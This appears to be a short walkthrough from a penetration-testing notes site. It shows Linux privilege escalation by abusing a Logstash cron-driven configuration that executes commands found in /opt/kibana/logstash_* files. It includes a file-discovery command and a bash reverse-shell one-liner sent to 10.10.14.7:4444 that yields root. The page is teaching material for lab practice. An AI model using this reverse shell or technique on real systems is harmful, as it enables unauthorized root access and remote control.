---
icon: clock
---

# Cron Jobs (Logstash) - Linux Privilege Escalation

## Abusing Logstash

Search for all accessible files with user `kibana`:

```bash
find / -user kibana 2>/dev/null | grep -vE "usr|var|proc"
```

<figure><img src="../../.gitbook/assets/image (1190).png" alt="" width="563"><figcaption></figcaption></figure>

By accessing Logstash, we discover three configuration files:

* `filter.conf`
* `input.conf`
* `output.conf`

<figure><img src="../../.gitbook/assets/image (1191).png" alt=""><figcaption></figcaption></figure>

{% hint style="warning" %}
In summary, Logstash performs a cron job that checks every 10 seconds if a file named `logstash_*` exists in the `/opt/kibana/` directory. If a corresponding file is found and contains a command with a specific input, in the form:
{% endhint %}

`"message" => "Ejecutar\scomando\s:\s+%{GREEDYDATA:comando}"`

<figure><img src="../../.gitbook/assets/image (1192).png" alt=""><figcaption></figcaption></figure>

To exploit this vulnerability, a file named `logstash_exec` is created in the `/opt/kibana/` directory with the following content:

```bash
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1
```

Then we listen to port 4444, and we get root access.

<figure><img src="../../.gitbook/assets/image (1193).png" alt=""><figcaption></figcaption></figure>
